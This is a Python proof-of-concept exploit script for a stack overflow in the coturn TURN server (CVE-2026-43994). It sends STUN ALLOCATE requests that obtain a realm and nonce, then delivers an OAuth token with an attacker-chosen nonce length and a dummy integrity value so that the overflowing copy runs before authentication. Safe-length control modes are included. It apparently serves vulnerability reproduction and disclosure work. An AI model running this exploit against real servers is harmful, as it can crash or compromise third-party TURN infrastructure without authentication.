#!/usr/bin/env python3
"""Loopback wire PoC for CVE-2026-43994 (coturn OAuth nonce overflow).

Step 1: bare ALLOCATE -> 401 challenge supplying REALM and NONCE.
Step 2: ALLOCATE with kid USERNAME, echoed REALM/NONCE, arbitrary 20-byte
        MESSAGE-INTEGRITY, and an encoded OAuth token whose nonce_len is
        attacker chosen. The server calls decode_oauth_token() before it
        verifies the HMAC, so the chosen token reaches the stack copy sink.

Usage: wire-poc.py HOST PORT MODE [KID] [TOKEN_FILE]
  MODE = challenge | overflow | safe16 | safe256
"""
import os
import socket
import struct
import sys
import zlib

FINGERPRINT_XOR = 0x5354554E
A_FINGERPRINT = 0x8028
from pathlib import Path

MAGIC = 0x2112A442
ALLOCATE = 0x0003
A_USERNAME = 0x0006
A_MI = 0x0008
A_ERROR_CODE = 0x0009
A_REALM = 0x0014
A_NONCE = 0x0015
A_REQ_TRANS = 0x0019
A_OAUTH_TOKEN = 0x001B

ROOT = Path(__file__).resolve().parent
INPUTS = ROOT.parent / "inputs"


def attr(t: int, value: bytes) -> bytes:
    return struct.pack(">HH", t, len(value)) + value + b"\0" * ((-len(value)) % 4)


def message(mtype: int, tid: bytes, attrs: bytes) -> bytes:
    body_len = len(attrs) + 8
    head = struct.pack(">HHI", mtype & 0xFFFF, body_len, MAGIC) + tid
    crc = (zlib.crc32(head + attrs) ^ FINGERPRINT_XOR) & 0xFFFFFFFF
    return head + attrs + attr(A_FINGERPRINT, struct.pack(">I", crc))


def parse_attrs(data: bytes):
    out = {}
    off = 20
    while off + 4 <= len(data):
        t, l = struct.unpack_from(">HH", data, off)
        val = data[off + 4 : off + 4 + l]
        out.setdefault(t, []).append(val)
        off += 4 + ((l + 3) // 4) * 4
    return out


def recv_stun(sock: socket.socket) -> bytes:
    sock.settimeout(3.0)
    data = sock.recv(65535)
    if len(data) < 20:
        raise RuntimeError(f"short STUN reply: {len(data)} bytes")
    return data


def main() -> None:
    host, port, mode = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    kid = sys.argv[4] if len(sys.argv) > 4 else "lab-kid"
    token_file = sys.argv[5] if len(sys.argv) > 5 else None
    tid = bytes.fromhex("0a0b0c0d0e0f101112131415")

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.bind(("127.0.0.1", 0))
        s.connect((host, port))
        bare = message(ALLOCATE, tid, attr(A_REQ_TRANS, bytes([17, 0, 0, 0])))
        print("REQ1_HEX", bare.hex())
        s.sendall(bare)
        reply = recv_stun(s)
        print("RESP1_HEX", reply.hex())
        attrs = parse_attrs(reply)
        err = attrs.get(A_ERROR_CODE, [b""])[0]
        code = (err[2] & 0x07) * 100 + err[3] if len(err) >= 4 else 0
        print("CHALLENGE_CODE", code)
        realm = attrs.get(A_REALM, [b""])[0]
        nonce = attrs.get(A_NONCE, [b""])[0]
        print("REALM", realm.decode("latin1"), "NONCE", nonce.decode("latin1"))

        if mode == "challenge":
            return
        if not realm or not nonce:
            raise RuntimeError("no REALM/NONCE in challenge; server not in long-term mode?")

        if token_file:
            token = Path(token_file).read_bytes()
        else:
            name = {
                "overflow": "nonce-990.bin",
                "safe16": "nonce-16-safe.bin",
                "safe256": "nonce-256-safe.bin",
            }[mode]
            token = (INPUTS / name).read_bytes()
        print("TOKEN_LEN", len(token), "NONCE_LEN_FIELD", token[:2].hex())

        crafted = b"".join(
            [
                attr(A_REQ_TRANS, bytes([17, 0, 0, 0])),
                attr(A_USERNAME, kid.encode()),
                attr(A_REALM, realm),
                attr(A_NONCE, nonce),
                attr(A_OAUTH_TOKEN, token),
                attr(A_MI, bytes(20)),  # arbitrary; not checked before the sink
            ]
        )
        req2 = message(ALLOCATE, tid, crafted)
        print("REQ2_HEX", req2.hex())
        s.sendall(req2)
        try:
            reply2 = recv_stun(s)
            print("RESP2_HEX", reply2.hex())
            a2 = parse_attrs(reply2)
            e2 = a2.get(A_ERROR_CODE, [b""])[0]
            code2 = (e2[2] & 0x07) * 100 + e2[3] if len(e2) >= 4 else 0
            print("FINAL_CODE", code2)
        except socket.timeout:
            print("RESP2_TIMEOUT server did not reply (likely aborted in the sink)")


if __name__ == "__main__":
    main()
